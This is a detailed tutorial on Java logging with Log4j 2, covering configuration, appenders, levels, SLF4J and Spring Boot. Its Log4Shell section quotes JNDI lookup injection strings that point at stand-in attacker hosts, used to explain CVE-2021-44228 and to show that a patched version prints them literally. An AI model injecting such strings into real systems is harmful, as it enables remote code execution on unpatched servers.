# Logging in Java Using Log4j

- **Video:** [starts at 44:56:28](https://www.youtube.com/watch?v=q6z_UCBM5Ek&t=161788s)
- **Lecturer's code:** none of the lecturer's repos (`spring6yt`, `spring6-course`, `hibernateyt`, `Javacode`, …) contains a Log4j project, so every example here is my own, written to follow the lecture: a plain Maven project with `log4j-api` + `log4j-core`, a `log4j2.xml` / `log4j2.properties` in `src/main/resources`, and `LogManager.getLogger(App.class)`.
- **Tested here with:** JDK 25, Log4j **2.26.1** (latest 2.x), SLF4J 2.0.17, Spring Boot 3.3.2. All outputs are real.

---

## 1. Why logging? Why not `System.out.println`?

When an app runs on a server, no one watches the console. When something breaks at 2 AM you need a **record**: what happened, when, in which class, on which thread, for which user.

| `System.out.println` | A logging framework |
|---|---|
| Always prints; you delete or comment it out before release | Turn messages on/off by **level** without changing code (`debug` in dev, `info` in prod) |
| Only goes to the console | Console, **files**, rolling files, databases, sockets, … at the same time |
| No time, class, thread or line number | Pattern adds date, level, class, thread, line, user id, … |
| Synchronized, slow, blocks | Buffered and optionally **asynchronous** |
| One switch for the whole app | Different level per package/class (`com.telusko.dao` = trace, rest = info) |
| Files grow forever | **Rolling**: new file by size/date, old ones zipped and deleted |

C++ comparison: like replacing `cerr << ...` debugging with a library such as spdlog / glog that has levels, sinks (= appenders) and formatting.

---

## 2. Logging libraries in Java (short history)

| Year | Library | Notes |
|---|---|---|
| 1999–2001 | **Log4j 1.x** (Apache, Ceki Gülcü) | The first popular one. **End of life August 2015**. Has unfixed CVEs: don't use it. |
| 2002 | **java.util.logging (JUL)** | Built into the JDK since **Java 1.4** (package `java.util.logging`). No dependency, but clumsy config, levels `SEVERE/WARNING/INFO/CONFIG/FINE/FINER/FINEST`. |
| 2005 | **SLF4J** | A **facade** (only an API). You code against `org.slf4j.Logger` and choose the real library at deploy time. |
| 2006 | **Logback** | Successor of Log4j 1 by the same author. Native SLF4J implementation. **Spring Boot's default.** |
| 2014 | **Log4j 2** (2.0 GA July 2014) | Complete rewrite, not compatible with Log4j 1. Separate API and core, garbage-free mode, async loggers, plugins. Current: **2.26.1**. (3.0.0 is still in beta.) |
| Dec 2021 | **Log4Shell** (CVE-2021-44228) | Remote code execution through message lookups in log4j-core 2.0-beta9 … 2.14.1. Fixed in 2.15–2.17.1 (section 16). |

So when the lecture says "Log4j" it means **Log4j 2** (package `org.apache.logging.log4j`). Log4j 1 used `org.apache.log4j.Logger` and `log4j.properties` — if you see those, it is the dead version.

Docs: https://logging.apache.org/log4j/2.x/

---

## 3. The built-in option first: java.util.logging

No dependency needed:

```java
import java.util.logging.Level;
import java.util.logging.Logger;

public class Jul {
    private static final Logger logger = Logger.getLogger(Jul.class.getName());

    public static void main(String[] args) {
        logger.finest("finest");
        logger.fine("fine");
        logger.config("config");
        logger.info("info: app started");
        logger.warning("warning: disk low");
        logger.severe("severe: db down");
        logger.log(Level.INFO, "user {0} logged in", "navin");
    }
}
```

Real output (goes to **stderr**, two lines per message):

```
Dec 18, 2026 8:04:17 PM Jul main
INFO: info: app started
Dec 18, 2026 8:04:17 PM Jul main
WARNING: warning: disk low
Dec 18, 2026 8:04:17 PM Jul main
SEVERE: severe: db down
...
```

FINEST, FINE and CONFIG are hidden: the default level is INFO (set in `$JAVA_HOME/conf/logging.properties`). It works, but changing the format/level needs a config file passed with `-Djava.util.logging.config.file=...`, which is why most projects use Log4j 2 or Logback.

---

## 4. Adding Log4j 2 to a Maven project

Log4j 2 is split into two jars:

| Artifact | What it is |
|---|---|
| `log4j-api` | The interfaces you code against: `Logger`, `LogManager`, `ThreadContext` |
| `log4j-core` | The implementation: appenders, layouts, config parsing |

`pom.xml` (search "log4j-core" on https://mvnrepository.com):

```xml
<properties>
    <log4j.version>2.26.1</log4j.version>
</properties>

<dependencies>
    <dependency>
        <groupId>org.apache.logging.log4j</groupId>
        <artifactId>log4j-api</artifactId>
        <version>${log4j.version}</version>
    </dependency>
    <dependency>
        <groupId>org.apache.logging.log4j</groupId>
        <artifactId>log4j-core</artifactId>
        <version>${log4j.version}</version>
    </dependency>
</dependencies>
```

Cleaner alternative: import the **BOM** once and drop the versions.

```xml
<dependencyManagement>
    <dependencies>
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-bom</artifactId>
            <version>2.26.1</version>
            <type>pom</type>
            <scope>import</scope>
        </dependency>
    </dependencies>
</dependencyManagement>
```

Gradle:

```groovy
implementation platform('org.apache.logging.log4j:log4j-bom:2.26.1')
implementation 'org.apache.logging.log4j:log4j-api'
implementation 'org.apache.logging.log4j:log4j-core'
```

> Only `log4j-api` without `log4j-core`? The API prints a status warning "Log4j API could not find a logging provider" and falls back to a simple logger. Add core.

---

## 5. The first logger

```java
package com.telusko.app;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

public class App {

    private static final Logger logger = LogManager.getLogger(App.class);

    public static void main(String[] args) {
        logger.trace("trace: entering levels()");
        logger.debug("debug: value of x = {}", 42);
        logger.info("info: application started");
        logger.warn("warn: disk space low");
        logger.error("error: could not connect to database");
        logger.fatal("fatal: out of memory, shutting down");
        System.out.println("logger name = " + logger.getName() + ", level = " + logger.getLevel());
    }
}
```

Points:

- **One logger per class**, `private static final`. The name is the class's full name `com.telusko.app.App` — that name is what the config uses to set levels per package.
- `LogManager.getLogger()` with no argument also works (it uses the calling class).
- Import from `org.apache.logging.log4j`, **not** `java.util.logging` or `org.apache.log4j` (Log4j 1). The IDE's auto-import often picks the wrong one.

### With no config file at all (real run)

```
2026-12-18T14:33:00.136976800Z main ERROR error: could not connect to database
2026-12-18T14:33:00.136976800Z main FATAL fatal: out of memory, shutting down
logger name = com.telusko.app.App, level = ERROR
```

Without a config, Log4j uses its **DefaultConfiguration**: console only, level **ERROR**. That's why beginners say "my `logger.info` prints nothing" — you need a config file.

---

## 6. Log levels

From most detailed to most severe:

| Level | `intLevel` | Use for | Example |
|---|---|---|---|
| `ALL` | MAX | config only: everything | |
| `TRACE` | 600 | very fine steps, method entry/exit | "building SQL" |
| `DEBUG` | 500 | developer details | "value of x = 42", SQL text |
| `INFO` | 400 | normal milestones | "app started", "order placed" |
| `WARN` | 300 | something odd, app continues | "disk 90% full", retrying |
| `ERROR` | 200 | an operation failed | "could not save marks" + exception |
| `FATAL` | 100 | app can't continue | "out of memory" |
| `OFF` | 0 | config only: nothing | |

**Rule:** a logger set to level L prints L **and everything more severe**. `info` → INFO, WARN, ERROR, FATAL.

Real runs of the program above:

| Root level in config | Printed |
|---|---|
| (no config) | ERROR, FATAL |
| `debug` | DEBUG, INFO, WARN, ERROR, FATAL (no TRACE) |
| `warn` | WARN, ERROR, FATAL |

Typical choice: **DEBUG in development, INFO (or WARN) in production**.

Logback and SLF4J have no FATAL (it maps to ERROR). JUL uses different names (SEVERE ≈ ERROR, WARNING ≈ WARN, FINE ≈ DEBUG, FINEST ≈ TRACE).

---

## 7. The configuration file

### Where Log4j looks (in this order)

1. System property `-Dlog4j2.configurationFile=path/or/url` (any name, any format).
2. On the classpath: `log4j2-test.properties`, `log4j2-test.yaml/.yml`, `log4j2-test.json/.jsn`, `log4j2-test.xml`.
3. On the classpath: `log4j2.properties`, `log4j2.yaml`, `log4j2.json`, `log4j2.xml`.
4. Nothing found → DefaultConfiguration (ERROR to console).

In a Maven project put the file in **`src/main/resources/log4j2.xml`** — Maven copies it to `target/classes`, which is on the classpath. Verified: with `log4j2.xml` in `target/classes`, it was used with no `-D` flag. Use `log4j2-test.xml` in `src/test/resources` for a different config in tests.

The name must be **`log4j2`**: a `log4j.xml` / `log4j.properties` is the Log4j 1 name and is ignored.

YAML/JSON need Jackson on the classpath; XML and properties need nothing extra.

### Anatomy of `log4j2.xml`

```xml
<?xml version="1.0" encoding="UTF-8"?>
<Configuration status="WARN">                       <!-- Log4j's OWN internal messages -->
    <Properties>                                      <!-- variables, used as ${NAME} -->
        <Property name="LOG_DIR">logs</Property>
        <Property name="PATTERN">%d{yyyy-MM-dd HH:mm:ss} %-5level [%t] %c{1}:%L - %msg%n</Property>
    </Properties>

    <Appenders>                                       <!-- WHERE logs go -->
        <Console name="Console" target="SYSTEM_OUT">
            <PatternLayout pattern="%highlight{%-5level} %c{1} - %msg%n"/>   <!-- HOW they look -->
        </Console>
        <File name="AppFile" fileName="${LOG_DIR}/app.log" append="true">
            <PatternLayout pattern="${PATTERN}"/>
        </File>
        <File name="ErrorFile" fileName="${LOG_DIR}/error.log">
            <PatternLayout pattern="${PATTERN}"/>
            <ThresholdFilter level="error" onMatch="ACCEPT" onMismatch="DENY"/>
        </File>
    </Appenders>

    <Loggers>                                         <!-- WHAT is logged, at which level -->
        <Logger name="com.telusko.dao" level="trace" additivity="false">
            <AppenderRef ref="Console"/>
        </Logger>
        <Root level="info">
            <AppenderRef ref="Console"/>
            <AppenderRef ref="AppFile"/>
            <AppenderRef ref="ErrorFile"/>
        </Root>
    </Loggers>
</Configuration>
```

Three building blocks:

| Block | Question | Examples |
|---|---|---|
| **Logger** | What is logged, at what level? | `Root`, `Logger name="com.telusko.dao"` |
| **Appender** | Where does it go? | `Console`, `File`, `RollingFile`, `JDBC`, `Socket`, `Async` |
| **Layout** | What does a line look like? | `PatternLayout`, `JsonTemplateLayout`, `HtmlLayout` |

`status="WARN"` controls Log4j's own internal "status logger" (config problems). Set `status="DEBUG"` to see how Log4j reads your config.

`monitorInterval="30"` on `<Configuration>` re-reads the file every 30 s, so you can change levels in production without a restart.

---

## 8. Appenders

### Console

`target="SYSTEM_OUT"` (default) or `SYSTEM_ERR`.

### File

`fileName`, `append="true"` (default; `false` = wipe on every start), `createOnDemand`, `immediateFlush`.

Real run of the config above, root = info:

- **Console**: INFO, WARN, ERROR, FATAL (colored by `%highlight` — real ANSI escape codes; in old Windows terminals they show as `←[31m`).
- **`logs/app.log`**: the same 4 lines, with line numbers from `%L`:
  ```
  2026-12-18 20:09:36 INFO  [main] App:30 - info: application started
  2026-12-18 20:09:36 WARN  [main] App:31 - warn: disk space low
  2026-12-18 20:09:36 ERROR [main] App:32 - error: could not connect to database
  2026-12-18 20:09:36 FATAL [main] App:33 - fatal: out of memory, shutting down
  ```
- **`logs/error.log`**: only the ERROR and FATAL lines (the `ThresholdFilter`).
- Running it again **appended**: 7 lines, then 11 after another run. The `logs` folder is created automatically.
- On Windows `%n` wrote CRLF (`\r\n`) line ends; on Linux it's `\n`.

### RollingFile

One file that grows forever is a problem (fills the disk, too big to open). A rolling file starts a new file when a **trigger** fires and keeps only some old ones.

```xml
<RollingFile name="Rolling" fileName="logs/app.log"
             filePattern="logs/app-%d{yyyy-MM-dd}-%i.log.gz">
    <PatternLayout pattern="%d{HH:mm:ss.SSS} %-5level %c{1} - %msg%n"/>
    <Policies>
        <SizeBasedTriggeringPolicy size="1 KB"/>     <!-- real apps: 10 MB -->
        <TimeBasedTriggeringPolicy/>                  <!-- new file when %d changes (daily here) -->
    </Policies>
    <DefaultRolloverStrategy max="3"/>               <!-- keep at most 3 per date (%i = 1..3) -->
</RollingFile>
```

- `fileName` = the **current** file. `filePattern` = the name for old files. `%d{...}` = date, `%i` = counter.
- Ending `filePattern` in `.gz` or `.zip` → old files are **compressed** automatically.
- The smallest unit in `%d{}` decides the time period: `yyyy-MM-dd` = daily, `yyyy-MM-dd-HH` = hourly.
- `CronTriggeringPolicy schedule="0 0 0 * * ?"` and `OnStartupTriggeringPolicy` exist too.
- To delete by age: `<DefaultRolloverStrategy><Delete basePath="logs"><IfFileName glob="app-*.log.gz"/><IfLastModified age="30d"/></Delete></DefaultRolloverStrategy>`.

Real run: logging 60 lines ("order number N processed successfully") with a 1 KB limit gave

```
logs/app.log                    780 bytes   (starts at "order number 49")
logs/app-2026-12-18-1.log.gz    ~151 bytes  (starts at "order number 1")
logs/app-2026-12-18-2.log.gz
logs/app-2026-12-18-3.log.gz
```

`-1` is the oldest. With more lines, `max="3"` would keep only the 3 newest archives and delete the oldest.

---

## 9. PatternLayout cheat sheet

| Pattern | Meaning | Example output |
|---|---|---|
| `%d` / `%d{HH:mm:ss.SSS}` / `%d{ISO8601}` | date and time | `19:52:41.123` |
| `%p` or `%level`, `%-5level` | level, padded to 5 left-aligned | `INFO ` |
| `%c` / `%logger` | logger name | `com.telusko.app.App` |
| `%c{1}` | last part only | `App` |
| `%logger{36}` | shortened to ~36 chars | `c.t.app.App` (when long) |
| `%C` / `%M` / `%L` / `%F` | caller class / method / **line** / file (slow: builds a stack trace) | `App:30` |
| `%t` / `%thread` | thread name | `main` |
| `%m` / `%msg` | the message | |
| `%n` | OS line separator | |
| `%ex` / `%throwable` / `%throwable{short}` | exception (full / first line) | |
| `%X{user}` / `%X` | ThreadContext (MDC) value / whole map | `navin` |
| `%highlight{...}` | color by level | |
| `%style{text}{red}` | fixed color | |
| `%pid`, `%sn` | process id, sequence number | |
| `%-20c`, `%.30m` | pad to 20 / truncate to 30 | |

Location patterns (`%C %M %L %F`) are expensive: avoid them in high-volume production logs.

Docs: https://logging.apache.org/log4j/2.x/manual/pattern-layout.html

---

## 10. Logger hierarchy and additivity

Logger names are dotted like packages, and form a tree:

```
Root
 └─ com
     └─ com.telusko
         ├─ com.telusko.app.App
         └─ com.telusko.dao
             └─ com.telusko.dao.StudentDao
```

- **Level inheritance:** a logger with no level of its own uses the nearest configured ancestor. `StudentDao` gets `trace` from `<Logger name="com.telusko.dao" level="trace">`; `App` gets `info` from Root.
- **Additivity (default `true`):** after a logger writes to its own appenders, the event is **also passed to the parent's appenders**.

`StudentDao`:

```java
logger.trace("dao trace: building SQL");
logger.debug("dao debug: select * from student");
logger.info("dao info: 3 students found");
```

Real runs:

| Config | Console | `app.log` |
|---|---|---|
| dao logger `trace`, `additivity="false"`, appender Console; Root `info` → Console + AppFile | TRACE, DEBUG, INFO **once each** | **0** dao lines |
| same, but `additivity="true"` | each dao line **twice** (dao's Console + Root's Console) | **3** dao lines — **including TRACE and DEBUG**, although Root is `info`! |

Lesson from the second row: **the level is checked only once, at the logger where the event starts**. When the event is passed up to the parent, the parent's *level* is ignored; only its *appenders* are used. To filter per appender use a filter on the appender or `<AppenderRef ref="AppFile" level="info"/>`.

Typical use: `additivity="false"` when you give a package its own appender (e.g. dao → `dao.log`) and don't want duplicates.

Quieting noisy libraries:

```xml
<Logger name="org.hibernate.SQL" level="debug"/>   <!-- see SQL -->
<Logger name="org.springframework" level="warn"/>
```

---

## 11. Filters

Filters decide per event: `ACCEPT`, `DENY` or `NEUTRAL` (ask the next filter).

```xml
<ThresholdFilter level="error" onMatch="ACCEPT" onMismatch="DENY"/>
```

= "only ERROR and more severe". Used above for `error.log`. Others: `LevelRangeFilter` (e.g. only WARN..INFO), `RegexFilter`, `MarkerFilter`, `BurstFilter` (rate limit), `ThreadContextMapFilter`.

Filters can be placed on the whole config, on a logger, on an `AppenderRef`, or on an appender.

---

## 12. The same config as `log4j2.properties`

```properties
status = warn

appender.console.type = Console
appender.console.name = Console
appender.console.layout.type = PatternLayout
appender.console.layout.pattern = %d{HH:mm:ss} %-5level %c{1} - %msg%n

logger.dao.name = com.telusko.dao
logger.dao.level = trace

rootLogger.level = warn
rootLogger.appenderRef.stdout.ref = Console
```

- `appender.<id>.*`, `logger.<id>.*`: the `<id>` (`console`, `dao`, `stdout`) is just a key you pick to group the lines.
- Since 2.17.2 you can write `rootLogger = INFO, Console` in one line.
- Real run: App (root `warn`) printed WARN, ERROR, FATAL; StudentDao (dao = `trace`, additive to root's Console) printed TRACE, DEBUG, INFO once.

XML is more common and easier to read for nested things (filters, rolling policies). Do **not** confuse with Log4j 1's `log4j.properties` (`log4j.rootLogger=DEBUG, stdout`) — that syntax doesn't work in Log4j 2.

---

## 13. Parameterized logging (`{}`) and lazy logging

```java
logger.debug("concatenation: user " + user + " report " + expensive());    // 1
logger.debug("placeholders: user {} report {}", user, expensive());         // 2
logger.debug("supplier: user {} report {}", () -> user, () -> expensive()); // 3
if (logger.isDebugEnabled()) logger.debug("guarded: {}", expensive());       // 4
logger.info("info with {} placeholders: {} and {}", 2, "first", "second");
logger.info("fewer args than placeholders: {} and {}", "only-one");
```

Real run with DEBUG **off** (root `info`):

```
   (expensive() was called)        <- from 1
   (expensive() was called)        <- from 2
INFO  App - info with 2 placeholders: first and second
WARN found 2 argument placeholders, but provided 1 for pattern `fewer args than placeholders: {} and {}`
INFO  App - fewer args than placeholders: only-one and {}
```

| Style | String built when level off? | Arguments evaluated when level off? |
|---|---|---|
| 1 Concatenation `"a" + x` | **yes** (wasted work) | yes |
| 2 Placeholders `{}` | **no** | **yes** (Java evaluates arguments before calling) |
| 3 Supplier lambda `() -> x` (since 2.4) | no | **no** |
| 4 `isDebugEnabled()` guard | no | no |

Rules:
- Always use `{}` instead of `+`.
- If an argument itself is expensive (a DB call, `toString()` of a huge object), use a lambda or a guard.
- Too few arguments → the extra `{}` stays literally and a status WARN is printed.

C++ comparison: like `fmt::format("{}", x)` / spdlog — formatting only happens if the message is actually written.

---

## 14. Logging exceptions

```java
try {
    int[] marks = new int[2];
    marks[5] = 10;
} catch (ArrayIndexOutOfBoundsException e) {
    logger.error("failed to save marks for student {}", 101, e);   // exception as LAST argument
    logger.error("only message: " + e.getMessage());               // no stack trace
}
```

Real output:

```
20:09:31.954 [main] ERROR com.telusko.app.App - failed to save marks for student 101
java.lang.ArrayIndexOutOfBoundsException: Index 5 out of bounds for length 2
	at com.telusko.app.App.exception(App.java:55)
	at com.telusko.app.App.main(App.java:18)
20:09:31.961 [main] ERROR com.telusko.app.App - only message: Index 5 out of bounds for length 2
```

- Pass the exception as the **last argument**, with no `{}` for it: Log4j sees it's a `Throwable` and prints the full stack trace (`%ex` / default `%xEx`).
- `e.getMessage()` alone loses the stack trace — you won't know where it failed.
- Don't do `e.printStackTrace()` (goes to stderr, not to your log files) **and** don't log and rethrow the same exception (it gets logged twice).

---

## 15. ThreadContext (MDC): adding user / request id to every line

In a web app, many requests are logged at the same time; you need to know which line belongs to which request.

```java
ThreadContext.put("user", "navin");
ThreadContext.put("requestId", "req-101");
logger.info("placing order");
logger.info("payment done");
ThreadContext.clearMap();          // ALWAYS clear (threads are reused in a pool)
```

Pattern: `%-5level %c{1} [user=%X{user} req=%X{requestId}] - %msg%n`

Real output (two users in a loop):

```
INFO  App [user=navin req=req-101] - placing order
INFO  App [user=navin req=req-101] - payment done
INFO  App [user=kiran req=req-102] - placing order
INFO  App [user=kiran req=req-102] - payment done
INFO  App [user= req=] - no context now
```

The values are stored per **thread**. In Spring, set them in a filter/interceptor at the start of a request and clear them in `finally`. SLF4J's name for the same thing is **MDC** (`MDC.put("user", ...)`); with `log4j-slf4j2-impl` they share the same map. Try-with-resources: `try (var c = CloseableThreadContext.put("user", u)) { ... }` clears automatically.

---

## 16. Lookups and Log4Shell

**Lookups** are `${prefix:name}` values that Log4j fills in **in the configuration**:

| Lookup | Value |
|---|---|
| `${sys:user.home}` | Java system property |
| `${env:HOME}` | environment variable |
| `${java:version}`, `${java:os}` | JVM / OS info |
| `${date:yyyy-MM-dd}` | current date (good in file names) |
| `${ctx:user}` | ThreadContext value |
| `${main:0}` | main() argument |
| `${LOG_DIR}` | a `<Property>` from the config |

Real run with pattern `[java ${java:version}] [os ${sys:os.name}] %msg%n`:

```
[java Java version 25.0.5.1] [os Windows 11] user typed: ...
```

### Log4Shell (CVE-2021-44228, December 2021)

In log4j-core 2.0-beta9 … 2.14.1, lookups were also run **on the log message itself**. One lookup was `${jndi:ldap://...}`, which makes Java download and run a class from a remote server. Any app that logged user input, e.g.

```java
logger.info("login failed for user " + username);   // username = "${jndi:ldap://attacker.com/a}"
```

could be taken over remotely. It scored CVSS 10.0 and affected a huge number of servers (Minecraft servers, iCloud, Steam, …).

Fixes: 2.15.0 (JNDI disabled by default), 2.16.0 (message lookups removed, JNDI off), 2.17.0 (recursion DoS, CVE-2021-45105), 2.17.1 (JDBC appender, CVE-2021-44832). **Use ≥ 2.17.1 — today simply the latest (2.26.1).**

Verified on 2.26.1: logging the text `${java:version} ${env:USERNAME} ${jndi:ldap://attacker.example/x}` — both with `{}` and with string concatenation — printed it **literally**, nothing was looked up:

```
20:09:30.707 [main] INFO  com.telusko.app.App - user typed: ${java:version} ${env:USERNAME} ${jndi:ldap://attacker.example/x}
20:09:30.712 [main] INFO  com.telusko.app.App - user typed (concatenated): ${java:version} ${env:USERNAME} ${jndi:ldap://attacker.example/x}
```

Lookups in the *config file* still work (shown above) — that's safe because you control that file. Note that Log4Shell was in `log4j-core` only; Logback and `log4j-api` alone were never affected.

---

## 17. SLF4J facade + Log4j 2 backend

Libraries (Spring, Hibernate, …) don't want to force a logging library on you, so they log through a facade. Code against **SLF4J**, choose the backend with a jar.

```java
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

public class Slf4jService {
    private static final Logger log = LoggerFactory.getLogger(Slf4jService.class);

    public void run() {
        log.info("hello from SLF4J, user {}", "navin");
        System.out.println("SLF4J logger class = " + log.getClass().getName());
    }
}
```

Add the bridge (it brings `slf4j-api` 2.0.17):

```xml
<dependency>
    <groupId>org.apache.logging.log4j</groupId>
    <artifactId>log4j-slf4j2-impl</artifactId>
    <version>${log4j.version}</version>
</dependency>
```

Real run: the message went through the same `log4j2.xml`, and the class printed was `org.apache.logging.slf4j.Log4jLogger`.

Bridges (pick the right direction!):

| Jar | Direction |
|---|---|
| `log4j-slf4j2-impl` | SLF4J 2.x API **→** Log4j 2 (use with SLF4J 2.x) |
| `log4j-slf4j-impl` | SLF4J 1.x API → Log4j 2 (old) |
| `log4j-to-slf4j` | Log4j 2 API **→** SLF4J (e.g. Logback). Used by Spring Boot's default starter |
| `log4j-jul` | java.util.logging → Log4j 2 |
| `log4j-1.2-api` | Log4j 1 API → Log4j 2 (migration help) |

`log4j-slf4j2-impl` + `log4j-to-slf4j` together = an infinite loop, so Log4j refuses to start (section 18).

---

## 18. Logging in Spring Boot

Spring Boot uses **SLF4J + Logback** out of the box (from `spring-boot-starter-logging`, pulled in by every starter). You write the same SLF4J code:

```java
@SpringBootApplication
public class BootApp implements CommandLineRunner {
    private static final Logger log = LoggerFactory.getLogger(BootApp.class);   // org.slf4j

    public static void main(String[] args) { SpringApplication.run(BootApp.class, args); }

    @Override
    public void run(String... args) {
        log.trace("trace from runner");
        log.debug("debug from runner");
        log.info("info from runner, user {}", "navin");
        log.warn("warn from runner");
        log.error("error from runner");
        System.out.println(">> SLF4J implementation: " + log.getClass().getName());
    }
}
```

(With Lombok you can write `@Slf4j` on the class instead of the logger line.)

**Default run** (Boot 3.3.2) — level INFO, Boot's own pattern:

```
2026-12-18T20:04:49.016+05:30  INFO 16664 --- [           main] com.telusko.boot.BootApp                 : info from runner, user navin
2026-12-18T20:04:49.018+05:30  WARN 16664 --- [           main] com.telusko.boot.BootApp                 : warn from runner
2026-12-18T20:04:49.018+05:30 ERROR 16664 --- [           main] com.telusko.boot.BootApp                 : error from runner
>> SLF4J implementation: ch.qos.logback.classic.Logger
```

Columns: time, level, **PID**, `---`, thread, logger, message.

### Configure in `application.properties` (no XML needed)

```properties
logging.level.root=warn
logging.level.com.telusko=debug
logging.level.org.hibernate.SQL=debug
logging.file.name=boot.log                 # or logging.file.path=logs  -> logs/spring.log
logging.pattern.console=%-5level %logger{20} : %msg%n
# Logback rolling (defaults: 10MB, 7 days)
logging.logback.rollingpolicy.max-file-size=10MB
logging.logback.rollingpolicy.max-history=7
```

Real run with those (passed as `--logging.level...` arguments): the console showed `DEBUG c.t.boot.BootApp : debug from runner` and Boot's own DEBUG line `Running with Spring Boot v3.3.2, Spring v6.1.11`; Spring's INFO lines were hidden (root = warn) except those from `com.telusko`; `boot.log` was created with the default file pattern. Other quick switches: `--debug` (debug for core loggers), `logging.group.*`, and `/actuator/loggers` to change levels at runtime. Spring Boot 3.4+ also has structured JSON logs: `logging.structured.format.console=ecs`.

For a full config file: `logback-spring.xml` (Logback) or `log4j2-spring.xml` (Log4j 2) in `src/main/resources`. The `-spring` name lets Boot handle it (and enables `<springProfile>`).

### Switching Spring Boot to Log4j 2

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter</artifactId>   <!-- or starter-web -->
    <exclusions>
        <exclusion>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-logging</artifactId>
        </exclusion>
    </exclusions>
</dependency>
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-log4j2</artifactId>
</dependency>
```

Real run: same output format, but `>> SLF4J implementation: org.apache.logging.slf4j.Log4jLogger`, and the jar contains `log4j-api`, `log4j-core`, `log4j-jul`, `log4j-slf4j2-impl` 2.23.1 (version managed by Boot) and no Logback.

**Forget the exclusion** and the app crashes at startup (real output):

```
SLF4J(W): Class path contains multiple SLF4J providers.
SLF4J(W): Found provider [org.apache.logging.slf4j.SLF4JServiceProvider@...]
SLF4J(W): Found provider [ch.qos.logback.classic.spi.LogbackServiceProvider@...]
Exception in thread "main" java.lang.ExceptionInInitializerError
Caused by: org.apache.logging.log4j.LoggingException: log4j-slf4j2-impl cannot be present with log4j-to-slf4j
```

With `spring-boot-starter-web`, exclude the logging starter from **every** starter that pulls it in (or use `mvn dependency:tree | grep logback` to check).

---

## 19. Async logging (for high throughput)

Writing to a file on the caller's thread slows the app. Two options:

1. **AsyncAppender** — wraps other appenders with a queue; works out of the box:
   ```xml
   <Async name="AsyncFile"><AppenderRef ref="AppFile"/></Async>
   ```
2. **Async loggers** (fastest) — need the LMAX Disruptor jar (`com.lmax:disruptor`); either all loggers async with `-Dlog4j2.contextSelector=org.apache.logging.log4j.core.async.AsyncLoggerContextSelector`, or mixed with `<AsyncLogger name="com.telusko" level="info"/>` / `<AsyncRoot>`.

Trade-off: if the JVM crashes, the last queued messages can be lost; and `%L`/`%C` location info is off by default in async loggers (`includeLocation="true"` to enable, but slower).

---

## 20. Best practices

1. `private static final Logger logger = LogManager.getLogger(X.class);` — one per class.
2. Use `{}` placeholders, never `+`; lambdas for expensive arguments.
3. Right level: don't log normal flow at ERROR; don't log secrets (passwords, tokens, card numbers).
4. Log exceptions with the exception object as the last argument; log once, where it's handled.
5. Rolling files with size + time limits and a delete/max policy.
6. Use ThreadContext/MDC for request id / user id; clear it.
7. Keep config out of code: change levels in `log4j2.xml` / `application.properties`.
8. Keep Log4j updated (≥ 2.17.1, best: latest).
9. Avoid `%L %C %M` in hot production paths.

---

## 21. Running the examples

Project layout:

```
log4j-demo/
├── pom.xml
└── src/main/
    ├── java/com/telusko/app/App.java
    ├── java/com/telusko/dao/StudentDao.java
    └── resources/log4j2.xml
```

Build and copy dependencies to `target/lib` (the `maven-dependency-plugin` `copy-dependencies` goal), then run. Quote `-D` arguments in PowerShell.

**Linux / macOS (bash):**

```bash
mvn -q package dependency:copy-dependencies -DoutputDirectory=target/lib
java -cp "target/classes:target/lib/*" com.telusko.app.App levels
java -cp "target/classes:target/lib/*" -Dlog4j2.configurationFile=configs/rolling.xml com.telusko.app.App roll
tail -f logs/app.log
```

**Command Prompt:**

```bat
mvn -q package dependency:copy-dependencies -DoutputDirectory=target/lib
java -cp "target/classes;target/lib/*" com.telusko.app.App levels
java -cp "target/classes;target/lib/*" -Dlog4j2.configurationFile=configs/rolling.xml com.telusko.app.App roll
type logs\app.log
```

**PowerShell:**

```powershell
mvn -q package dependency:copy-dependencies "-DoutputDirectory=target/lib"
java -cp "target/classes;target/lib/*" com.telusko.app.App levels
java -cp "target/classes;target/lib/*" "-Dlog4j2.configurationFile=configs/rolling.xml" com.telusko.app.App roll
Get-Content logs\app.log -Wait     # like tail -f
```

(Classpath separator: `:` on Linux/macOS, `;` on Windows.) In IntelliJ/Eclipse just run `main` — `src/main/resources/log4j2.xml` is found automatically.

Spring Boot app with a level override:

```bash
java -jar target/app.jar --logging.level.com.telusko=debug          # all shells
```

---

## 22. Common errors

| Symptom | Cause | Fix |
|---|---|---|
| `logger.info` prints nothing, only ERROR shows | No config found → default level ERROR | Put `log4j2.xml` in `src/main/resources` (name must be `log4j2`, not `log4j`) |
| `ERROR Appenders contains an invalid element or attribute "Consol"` + `Unable to locate appender "C" for logger config "root"` | Typo in config (real run); Log4j fell back and nothing reached the console you expected | Fix the element name / `ref` must match an appender `name` exactly (case-sensitive) |
| `Log4j API could not find a logging provider` | Only `log4j-api` on the classpath | Add `log4j-core` |
| Every line appears twice | Additivity: same appender on child logger and root | `additivity="false"` on the child |
| DEBUG lines appear in a file although root is INFO | Level checked only at the originating logger | Put `level` on the `AppenderRef` or a `ThresholdFilter` on the appender |
| `{}` printed literally | Fewer arguments than placeholders (status WARN printed) | Match arguments to `{}` |
| No stack trace in the log | Logged `e.getMessage()` / used `{}` for the exception | Pass `e` as the last argument without `{}` |
| `ClassNotFoundException: org.apache.log4j.Logger` | Log4j 1 code/imports | Use `org.apache.logging.log4j.*` (or the `log4j-1.2-api` bridge) |
| `SLF4J(W): No SLF4J providers were found` / `NOP` logger | SLF4J API without a backend | Add `log4j-slf4j2-impl` (or Logback) |
| `LoggingException: log4j-slf4j2-impl cannot be present with log4j-to-slf4j` | Spring Boot: log4j2 starter added without excluding `spring-boot-starter-logging` | Exclude it (section 18) |
| `←[32mINFO←[m` garbage in old Windows console | `%highlight` ANSI codes | Use Windows Terminal, or `%highlight{...}{disableAnsi=true}` |
| Log file never rolls / deleted logs keep coming back | Wrong `filePattern` (no `%i` with size trigger, or `%d` missing for time trigger) | Include `%d{...}` and `%i` |

---

## Quick Revision

| Topic | Key point |
|---|---|
| Why logging | Levels, many destinations, timestamps/class/thread, rolling files, no code change to switch on/off |
| Libraries | JUL (JDK 1.4), Log4j 1 (dead since 2015), SLF4J (facade), Logback (Boot default), **Log4j 2** (2.26.1) |
